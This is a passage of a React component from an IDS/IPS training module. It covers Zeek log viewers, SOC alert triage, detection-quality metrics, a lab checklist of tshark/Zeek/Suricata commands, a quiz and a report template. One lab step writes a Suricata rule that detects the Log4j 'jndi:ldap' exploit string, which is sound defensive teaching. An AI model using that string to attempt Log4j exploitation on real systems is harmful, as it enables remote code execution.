                      <tbody className="divide-y divide-[#E5E5E5]">
                        {filteredConn.map((row) => (
                          <tr key={row.uid} className="hover:bg-[#FAFAFA]">
                            <td className="p-2 font-bold text-[#C2410C]">{row.uid}</td>
                            <td className="p-2">{row.ts}</td>
                            <td className="p-2">{row.orig_h}:{row.orig_p} &rarr; {row.resp_h}:{row.resp_p}</td>
                            <td className="p-2 uppercase">{row.proto}/{row.service}</td>
                            <td className="p-2">{row.duration}s</td>
                            <td className="p-2">{row.orig_bytes} / {row.resp_bytes}</td>
                            <td className="p-2 font-bold text-[#111111]">{row.conn_state}</td>
                            <td className="p-2 font-sans text-xs text-[#555555]">{row.note}</td>
                          </tr>
                        ))}
                      </tbody>
                    </table>
                  </div>
                </div>

                {/* dns.log & http.log */}
                <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                  <div className="p-4 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                    <div className="font-mono font-bold text-xs text-[#111111] mb-2">ZEEK dns.log (Naming Telemetry)</div>
                    {filteredDns.length > 0 ? (
                      <div className="space-y-2 text-[11px] font-mono">
                        {filteredDns.map((d, i) => (
                          <div key={i} className="p-2.5 bg-white rounded-xl border border-[#E5E5E5] space-y-1">
                            <div><span className="text-[#555555]">UID:</span> <span className="font-bold text-[#C2410C]">{d.uid}</span></div>
                            <div><span className="text-[#555555]">Query:</span> {d.query} ({d.qtype_name})</div>
                            <div><span className="text-[#555555]">Answer:</span> <span className="text-rose-700 font-bold">{d.answers}</span></div>
                          </div>
                        ))}
                      </div>
                    ) : (
                      <div className="p-4 text-center text-xs text-[#555555] font-mono">No matching records in dns.log</div>
                    )}
                  </div>

                  <div className="p-4 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                    <div className="font-mono font-bold text-xs text-[#111111] mb-2">ZEEK http.log (Application Records)</div>
                    {filteredHttp.length > 0 ? (
                      <div className="space-y-2 text-[11px] font-mono">
                        {filteredHttp.map((h, i) => (
                          <div key={i} className="p-2.5 bg-white rounded-xl border border-[#E5E5E5] space-y-1">
                            <div><span className="text-[#555555]">UID:</span> <span className="font-bold text-[#C2410C]">{h.uid}</span></div>
                            <div><span className="text-[#555555]">Request:</span> {h.method} {h.host}{h.uri} &rarr; <span className="text-emerald-700 font-bold">{h.status_code}</span></div>
                            <div className="text-[10px] text-[#555555] truncate"><span className="text-[#555555]">Body:</span> {h.request_body_snippet}</div>
                          </div>
                        ))}
                      </div>
                    ) : (
                      <div className="p-4 text-center text-xs text-[#555555] font-mono">No matching records in http.log</div>
                    )}
                  </div>
                </div>
              </div>
            </div>

            {/* SIMULATOR 4: SIEM Alert Triage Queue */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex flex-wrap items-center justify-between gap-3 mb-4 pb-4 border-b border-[#E5E5E5]">
                <div>
                  <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                    SIMULATOR 4
                  </span>
                  <h3 className="text-xl font-bold text-[#111111] mt-2">
                    SOC Tier 1 SIEM Alert Triage &amp; Incident Escalation Queue
                  </h3>
                </div>
                <button
                  onClick={resetTriageQueue}
                  className="px-3 py-1.5 rounded-xl border border-[#D4D4D8] text-xs font-semibold text-[#555555] hover:bg-[#F4F4F5] transition cursor-pointer flex items-center gap-1.5"
                >
                  <RefreshCw size={13} />
                  Reset Queue
                </button>
              </div>

              <div className="space-y-4">
                {triageAlerts.map((al) => (
                  <div
                    key={al.id}
                    className={`p-5 rounded-xl border transition ${
                      al.status === "Resolved"
                        ? "bg-[#FAFAFA] border-[#D4D4D8] opacity-80"
                        : "bg-[#FAFAFA] border-[#E5E5E5]"
                    }`}
                  >
                    <div className="flex flex-wrap items-center justify-between gap-2 mb-2">
                      <div className="flex items-center gap-2">
                        <span className="font-mono text-xs font-bold text-[#C2410C] bg-[#F4F4F5] px-2 py-0.5 rounded border border-[#E5E5E5]">
                          {al.id}
                        </span>
                        <h4 className="font-bold text-[#111111] text-sm">{al.title}</h4>
                      </div>
                      <span
                        className={`text-[10px] font-bold px-2 py-0.5 rounded ${
                          al.severity === "Critical"
                            ? "bg-rose-100 text-rose-800"
                            : "bg-amber-100 text-amber-800"
                        }`}
                      >
                        {al.severity} Severity
                      </span>
                    </div>

                    <div className="grid grid-cols-1 sm:grid-cols-3 gap-2 text-xs font-mono text-[#555555] my-2">
                      <div><span className="text-[#555555]">Source:</span> {al.src}</div>
                      <div><span className="text-[#555555]">Destination:</span> {al.dst}</div>
                      <div><span className="text-[#555555]">Asset:</span> {al.assetTier}</div>
                    </div>

                    <div className="flex items-center justify-between pt-3 mt-3 border-t border-[#E5E5E5]">
                      <div className="text-xs text-[#555555]">
                        {al.status === "Resolved" ? (
                          <span className="font-bold text-emerald-700 font-mono">
                            Disposition: {al.disposition}
                          </span>
                        ) : (
                          <span>Confidence: {al.confidence}</span>
                        )}
                      </div>

                      {al.status !== "Resolved" && (
                        <div className="flex flex-wrap items-center gap-2">
                          <button
                            onClick={() => handleTriageAction(al.id, "False Positive / Whitelisted")}
                            className="px-2.5 py-1 bg-white hover:bg-[#F4F4F5] text-[#555555] text-xs font-bold rounded-lg border border-[#D4D4D8] transition cursor-pointer"
                          >
                            Mark Benign
                          </button>
                          <button
                            onClick={() => handleTriageAction(al.id, "Escalated to Tier 2 P1 Incident")}
                            className="px-2.5 py-1 bg-[#111111] hover:bg-[#27272A] text-white text-xs font-bold rounded-lg transition cursor-pointer"
                          >
                            Escalate Incident
                          </button>
                        </div>
                      )}
                    </div>
                  </div>
                ))}
              </div>
            </div>

            {/* SIMULATOR 5: Detection Quality & Confusion Matrix Calculator */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex flex-wrap items-center justify-between gap-3 mb-4 pb-4 border-b border-[#E5E5E5]">
                <div>
                  <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                    SIMULATOR 5
                  </span>
                  <h3 className="text-xl font-bold text-[#111111] mt-2">
                    Detection Quality Engineering &amp; Confusion Matrix Calculator
                  </h3>
                </div>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-3 gap-6 mb-6">
                <div className="space-y-4">
                  <div>
                    <div className="flex justify-between text-xs font-bold text-[#555555] mb-1">
                      <span>Ground Truth Malicious Events:</span>
                      <span className="font-mono text-[#C2410C] font-bold">{maliciousEvents}</span>
                    </div>
                    <input
                      type="range"
                      min={10}
                      max={500}
                      step={10}
                      value={maliciousEvents}
                      onChange={(e) => setMaliciousEvents(Number(e.target.value))}
                      className="w-full accent-[#111111]"
                    />
                  </div>

                  <div>
                    <div className="flex justify-between text-xs font-bold text-[#555555] mb-1">
                      <span>Ground Truth Benign Events:</span>
                      <span className="font-mono text-[#C2410C] font-bold">{benignEvents}</span>
                    </div>
                    <input
                      type="range"
                      min={500}
                      max={10000}
                      step={100}
                      value={benignEvents}
                      onChange={(e) => setBenignEvents(Number(e.target.value))}
                      className="w-full accent-[#111111]"
                    />
                  </div>

                  <div>
                    <div className="flex justify-between text-xs font-bold text-[#555555] mb-1">
                      <span>Detection Sensitivity Threshold:</span>
                      <span className="font-mono text-[#C2410C] font-bold">{detectionSensitivity}%</span>
                    </div>
                    <input
                      type="range"
                      min={20}
                      max={99}
                      step={1}
                      value={detectionSensitivity}
                      onChange={(e) => setDetectionSensitivity(Number(e.target.value))}
                      className="w-full accent-[#C2410C]"
                    />
                    <div className="flex justify-between text-[10px] text-[#555555]">
                      <span>Conservative (Few FPs)</span>
                      <span>Aggressive (High Recall)</span>
                    </div>
                  </div>
                </div>

                <div className="md:col-span-2 space-y-4">
                  {/* Confusion Matrix Table */}
                  <div className="p-4 bg-[#FAFAFA] rounded-xl border border-[#E5E5E5]">
                    <div className="text-xs font-bold text-[#111111] mb-2">2&times;2 CONTINGENCY MATRIX:</div>
                    <div className="grid grid-cols-2 gap-3 text-xs font-mono">
                      <div className="p-3 bg-white rounded-xl border border-emerald-300">
                        <span className="text-[10px] text-emerald-800 block font-bold">TRUE POSITIVES (TP):</span>
                        <span className="text-xl font-extrabold text-emerald-700">{qualityMetrics.tp}</span>
                        <span className="text-[10px] text-[#555555] block mt-0.5">Correctly Detected Attacks</span>
                      </div>
                      <div className="p-3 bg-white rounded-xl border border-rose-300">
                        <span className="text-[10px] text-rose-800 block font-bold">FALSE POSITIVES (FP):</span>
                        <span className="text-xl font-extrabold text-rose-700">{qualityMetrics.fp}</span>
                        <span className="text-[10px] text-[#555555] block mt-0.5">Benign Traffic Flagged as Attacks</span>
                      </div>
                      <div className="p-3 bg-white rounded-xl border border-amber-300">
                        <span className="text-[10px] text-amber-800 block font-bold">FALSE NEGATIVES (FN):</span>
                        <span className="text-xl font-extrabold text-amber-700">{qualityMetrics.fn}</span>
                        <span className="text-[10px] text-[#555555] block mt-0.5">Missed Real Attacks</span>
                      </div>
                      <div className="p-3 bg-white rounded-xl border border-[#D4D4D8]">
                        <span className="text-[10px] text-[#555555] block font-bold">TRUE NEGATIVES (TN):</span>
                        <span className="text-xl font-extrabold text-[#555555]">{qualityMetrics.tn}</span>
                        <span className="text-[10px] text-[#555555] block mt-0.5">Benign Traffic Passed Cleanly</span>
                      </div>
                    </div>
                  </div>

                  {/* Calculated KPI Badges */}
                  <div className="grid grid-cols-4 gap-2 text-center text-xs font-mono">
                    <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                      <span className="text-[10px] text-[#555555] block">PRECISION</span>
                      <span className="text-base font-bold text-[#C2410C]">{qualityMetrics.precision}%</span>
                    </div>
                    <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                      <span className="text-[10px] text-[#555555] block">RECALL</span>
                      <span className="text-base font-bold text-[#111111]">{qualityMetrics.recall}%</span>
                    </div>
                    <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                      <span className="text-[10px] text-[#555555] block">FALSE POS. RATE</span>
                      <span className="text-base font-bold text-rose-700">{qualityMetrics.fpr}%</span>
                    </div>
                    <div className="p-3 bg-white rounded-xl border border-[#E5E5E5]">
                      <span className="text-[10px] text-[#555555] block">F1-SCORE</span>
                      <span className="text-base font-bold text-[#C2410C]">{qualityMetrics.f1}%</span>
                    </div>
                  </div>

                  {/* Operational Fatigue Status */}
                  <div className="p-3 bg-white rounded-xl border border-[#E5E5E5] text-xs flex items-center justify-between">
                    <div>
                      <span className="text-[10px] font-mono text-[#555555] block">ANALYST BURDEN:</span>
                      <span className="font-semibold text-[#111111]">{qualityMetrics.dailyAlertVolume} Alerts Generated</span>
                    </div>
                    <span
                      className={`px-3 py-1 rounded-full text-xs font-bold ${
                        qualityMetrics.fatigueColor === "emerald"
                          ? "bg-emerald-100 text-emerald-800"
                          : qualityMetrics.fatigueColor === "amber"
                          ? "bg-amber-100 text-amber-800"
                          : "bg-rose-100 text-rose-800"
                      }`}
                    >
                      {qualityMetrics.fatigueStatus}
                    </span>
                  </div>
                </div>
              </div>
            </div>
          </div>
        )}

        {/* TAB 3: HANDS-ON LAB 20.1 */}
        {activeTab === "lab" && (
          <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5] space-y-8">
            <div className="flex flex-wrap items-center justify-between gap-4 pb-4 border-b border-[#E5E5E5]">
              <div>
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  LAB 20.1
                </span>
                <h2 className="text-2xl font-bold text-[#111111] mt-2">
                  IDS/IPS Detection Engineering &amp; SOC Investigation Lab
                </h2>
                <p className="text-[#555555] text-xs mt-1">
                  Complete the 9-point operational checklist to validate Suricata detection rules, Zeek correlation, and incident triage.
                </p>
              </div>
              <div className="flex items-center gap-2">
                <span className="text-xs font-mono font-bold text-[#555555]">
                  Progress: {Object.values(checkedItems).filter(Boolean).length} / 9 Completed
                </span>
                <button
                  onClick={() => setCheckedItems({})}
                  className="px-3 py-1.5 rounded-xl border border-[#D4D4D8] text-xs font-semibold text-[#555555] hover:bg-[#F4F4F5] transition cursor-pointer"
                >
                  Reset Checklist
                </button>
              </div>
            </div>

            <div className="space-y-4">
              {[
                {
                  id: 1,
                  title: "1. Establish Baseline Profile from Benign PCAP in Wireshark",
                  cmd: "tshark -r benign-baseline.pcap -q -z conv,ip",
                  desc: "Document communicating endpoints, normal web ports (80/443), and expected query volume.",
                },
                {
                  id: 2,
                  title: "2. Process Offline Capture with Zeek Telemetry Engine",
                  cmd: "mkdir zeek-logs && cd zeek-logs && zeek -r ../suspicious-activity.pcap",
                  desc: "Generate structured conn.log, dns.log, and http.log records from packet capture.",
                },
                {
                  id: 3,
                  title: "3. Run Suricata in Offline Inspection Mode against PCAP",
                  cmd: "suricata -r suspicious-activity.pcap -c /etc/suricata/suricata.yaml -l ./suricata-output",
                  desc: "Execute rule inspection pipeline and verify generation of structured eve.json events.",
                },
                {
                  id: 4,
                  title: "4. Author Custom Detection Rule for Suspicious Pattern",
                  cmd: 'echo \'alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LOCAL Log4j RCE Attempt"; flow:to_server,established; content:"jndi:ldap"; nocase; sid:1000021; rev:1;)\' >> /etc/suricata/rules/local.rules',
                  desc: "Create local rule with unique SID, revision tracking, and established flow modifier.",
                },
                {
                  id: 5,
                  title: "5. Validate Suricata Rule Syntax and Engine Configuration",
                  cmd: "suricata -T -c /etc/suricata/suricata.yaml",
                  desc: "Verify that all custom rules and keywords parse with zero syntax errors before testing.",
                },
                {
                  id: 6,
                  title: "6. Extract Connection Flow Records with zeek-cut",
                  cmd: "zeek-cut ts id.orig_h id.resp_h id.resp_p proto duration conn_state < conn.log | grep 'SF'",
                  desc: "Isolate established sessions and observe connection state indicators.",
                },
                {
                  id: 7,
                  title: "7. Cross-Correlate Suricata Alert with Zeek UID and DNS",
                  cmd: "grep '1000021' suricata-output/eve.json | jq '.src_ip, .dest_ip, .timestamp'",
                  desc: "Match alert timestamps with corresponding queries in dns.log and sessions in conn.log.",
                },
                {
                  id: 8,
                  title: "8. Construct SOC Triage Matrix for Benign vs Malicious Events",
                  cmd: "# Document disposition: Close Benign, Suppress Noisy Rule, or Escalate P1 Incident.",
                  desc: "Apply asset criticality (Tier 1 vs Tier 3) and evaluate confidence vs severity.",
                },
                {
                  id: 9,
                  title: "9. Calculate Precision, Recall, and False-Positive Rate",
                  cmd: "# Compute Precision = TP/(TP+FP) and Recall = TP/(TP+FN) against ground truth test set.",
                  desc: "Verify detection accuracy and document tuning adjustments to minimize analyst fatigue.",
                },
              ].map((item) => (
                <div
                  key={item.id}
                  onClick={() => toggleCheck(item.id)}
                  className={`p-4 rounded-xl border transition cursor-pointer flex items-start gap-4 ${
                    checkedItems[item.id]
                      ? "bg-emerald-50/50 border-emerald-300"
                      : "bg-[#FAFAFA] border-[#E5E5E5] hover:border-[#D4D4D8]"
                  }`}
                >
                  <div className="pt-0.5">
                    {checkedItems[item.id] ? (
                      <CheckCircle2 className="text-emerald-600" size={20} />
                    ) : (
                      <div className="w-5 h-5 rounded-md border-2 border-[#6B6B6B]" />
                    )}
                  </div>
                  <div className="flex-1">
                    <h4 className="text-sm font-bold text-[#111111]">{item.title}</h4>
                    <p className="text-xs text-[#555555] my-1">{item.desc}</p>
                    <div className="relative mt-2">
                      <pre className="p-3 bg-[#111111] text-neutral-200 rounded-xl font-mono text-[11px] overflow-x-auto whitespace-pre-wrap">
                        {item.cmd}
                      </pre>
                      <button
                        onClick={(e) => {
                          e.stopPropagation();
                          handleCopy(item.cmd, `lab-${item.id}`);
                        }}
                        className="absolute top-2 right-2 p-1.5 rounded-lg bg-[#262626] text-neutral-300 hover:text-white transition cursor-pointer"
                        title="Copy command"
                      >
                        {copiedKey === `lab-${item.id}` ? <Check size={13} className="text-emerald-400" /> : <Copy size={13} />}
                      </button>
                    </div>
                  </div>
                </div>
              ))}
            </div>
          </div>
        )}

        {/* TAB 4: KNOWLEDGE CHECK (10 Questions) */}
        {activeTab === "quiz" && (
          <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5] space-y-8">
            <div className="flex flex-wrap items-center justify-between gap-4 pb-4 border-b border-[#E5E5E5]">
              <div>
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  ASSESSMENT
                </span>
                <h2 className="text-2xl font-bold text-[#111111] mt-2">
                  Module 20 Technical Knowledge Check
                </h2>
                <p className="text-[#555555] text-xs mt-1">
                  10 comprehensive questions on IDS/IPS architecture, Suricata/Snort 3 rules, Zeek correlation, and SOC triage.
                </p>
              </div>

              {quizSubmitted ? (
                <div className="flex items-center gap-3">
                  <div className="text-right">
                    <div className="text-xs text-[#555555]">Final Score</div>
                    <div className="text-lg font-bold font-mono text-[#C2410C]">
                      {calculateScore()} / {quizQuestions.length} ({Math.round((calculateScore() / quizQuestions.length) * 100)}%)
                    </div>
                  </div>
                  <button
                    onClick={resetQuiz}
                    className="px-4 py-2 rounded-xl bg-[#111111] text-white text-xs font-bold hover:bg-[#C2410C] transition cursor-pointer"
                  >
                    Retake Quiz
                  </button>
                </div>
              ) : (
                <button
                  onClick={() => setQuizSubmitted(true)}
                  disabled={Object.keys(quizAnswers).length < quizQuestions.length}
                  className={`px-5 py-2.5 rounded-xl text-xs font-bold transition ${
                    Object.keys(quizAnswers).length === quizQuestions.length
                      ? "bg-[#111111] text-white hover:bg-[#27272A] cursor-pointer"
                      : "bg-[#E5E5E5] text-[#555555] cursor-not-allowed"
                  }`}
                >
                  Submit Answers ({Object.keys(quizAnswers).length}/{quizQuestions.length})
                </button>
              )}
            </div>

            <div className="space-y-6">
              {quizQuestions.map((q, idx) => (
                <div key={q.id} className="p-5 rounded-xl bg-[#FAFAFA] border border-[#E5E5E5]">
                  <div className="flex items-start gap-3 mb-3">
                    <span className="w-6 h-6 rounded-lg bg-[#111111] text-white text-xs font-mono font-bold flex items-center justify-center shrink-0">
                      {idx + 1}
                    </span>
                    <h4 className="text-sm font-bold text-[#111111] leading-snug">{q.question}</h4>
                  </div>

                  <div className="space-y-2 mt-3 pl-9">
                    {q.options.map((opt, optIdx) => {
                      const isSelected = quizAnswers[q.id] === optIdx;
                      const isCorrect = q.correct === optIdx;
                      let btnStyle = "bg-white border-[#E5E5E5] text-[#111111] hover:border-[#6B6B6B]";

                      if (quizSubmitted) {
                        if (isCorrect) {
                          btnStyle = "bg-emerald-100 border-emerald-400 text-emerald-950 font-bold";
                        } else if (isSelected && !isCorrect) {
                          btnStyle = "bg-rose-100 border-rose-400 text-rose-950 font-medium";
                        } else {
                          btnStyle = "bg-white/50 border-[#E5E5E5] text-[#555555] opacity-60";
                        }
                      } else if (isSelected) {
                        btnStyle = "bg-[#F4F4F5] border-[#C2410C] text-[#C2410C] font-bold";
                      }

                      return (
                        <button
                          key={optIdx}
                          disabled={quizSubmitted}
                          onClick={() => handleQuizSelect(q.id, optIdx)}
                          className={`w-full text-left p-3 rounded-xl border text-xs transition cursor-pointer flex items-center justify-between ${btnStyle}`}
                        >
                          <span>{opt}</span>
                          {quizSubmitted && isCorrect && <CheckCircle2 size={15} className="text-emerald-700 shrink-0 ml-2" />}
                        </button>
                      );
                    })}
                  </div>

                  {quizSubmitted && (
                    <div className="mt-3 pl-9 text-xs text-[#555555] bg-[#F4F4F5] p-3 rounded-xl border border-[#E5E5E5]">
                      <span className="font-bold text-[#111111] block mb-0.5">Rationale:</span>
                      {q.explanation}
                    </div>
                  )}
                </div>
              ))}
            </div>
          </div>
        )}

        {/* TAB 5: SRE INCIDENT REPORT DELIVERABLE */}
        {activeTab === "audit" && (
          <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5] space-y-6">
            <div className="flex flex-wrap items-center justify-between gap-4 pb-4 border-b border-[#E5E5E5]">
              <div>
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  DELIVERABLE TEMPLATE
                </span>
                <h2 className="text-2xl font-bold text-[#111111] mt-2">
                  SOC Incident Assessment &amp; Detection Engineering Report
                </h2>
                <p className="text-[#555555] text-xs mt-1">
                  Ready-to-use Markdown post-incident review deliverable for SOC engineering and detection audits.
                </p>
              </div>

              <button
                onClick={() => handleCopy(socIncidentReport, "soc-report")}
                className="flex items-center gap-2 px-4 py-2 rounded-xl bg-[#111111] text-white text-xs font-bold hover:bg-[#C2410C] transition cursor-pointer"
              >
                {copiedKey === "soc-report" ? (
                  <>
                    <Check size={14} className="text-emerald-400" />
                    <span>Copied Markdown!</span>
                  </>
                ) : (
                  <>
                    <Copy size={14} />
                    <span>Copy Full Report Template</span>
                  </>
                )}
              </button>
            </div>

            <div className="bg-[#111111] rounded-xl p-5 border border-[#111111] font-mono text-[11px] text-neutral-300 max-h-96 overflow-y-auto leading-relaxed whitespace-pre-wrap">
              {socIncidentReport}
            </div>
          </div>
        )}

        {/* Footer Navigation Bar */}
        <div className="module-footer-nav mt-10 pt-6 border-t border-[#E5E5E5] flex flex-wrap items-center justify-between gap-4">
          <button
            onClick={() => {
              navigate("/learning/networks/attacks-defenses");
              window.scrollTo({ top: 0, behavior: "smooth" });
            }}
            className="flex items-center gap-2 px-4 py-2 rounded-xl border border-[#E5E5E5] bg-white text-xs font-bold text-[#555555] hover:border-[#E5E5E5] hover:text-[#C2410C] transition cursor-pointer"
          >
            <ArrowLeft size={16} />
            <span>Previous: Module 19 — Attacks &amp; Countermeasures</span>
          </button>

          <button
            onClick={() => {
              navigate("/learning/networks/network-automation");
              window.scrollTo({ top: 0, behavior: "smooth" });
            }}
            className="flex items-center gap-2 px-4 py-2 rounded-xl bg-[#111111] text-xs font-bold text-white hover:bg-[#C2410C] transition cursor-pointer"
          >
            <span>Next: Module 21 — Network Programming &amp; Automation</span>
            <ArrowRight size={16} />
          </button>
        </div>
      </div>
    </div>
  );
}
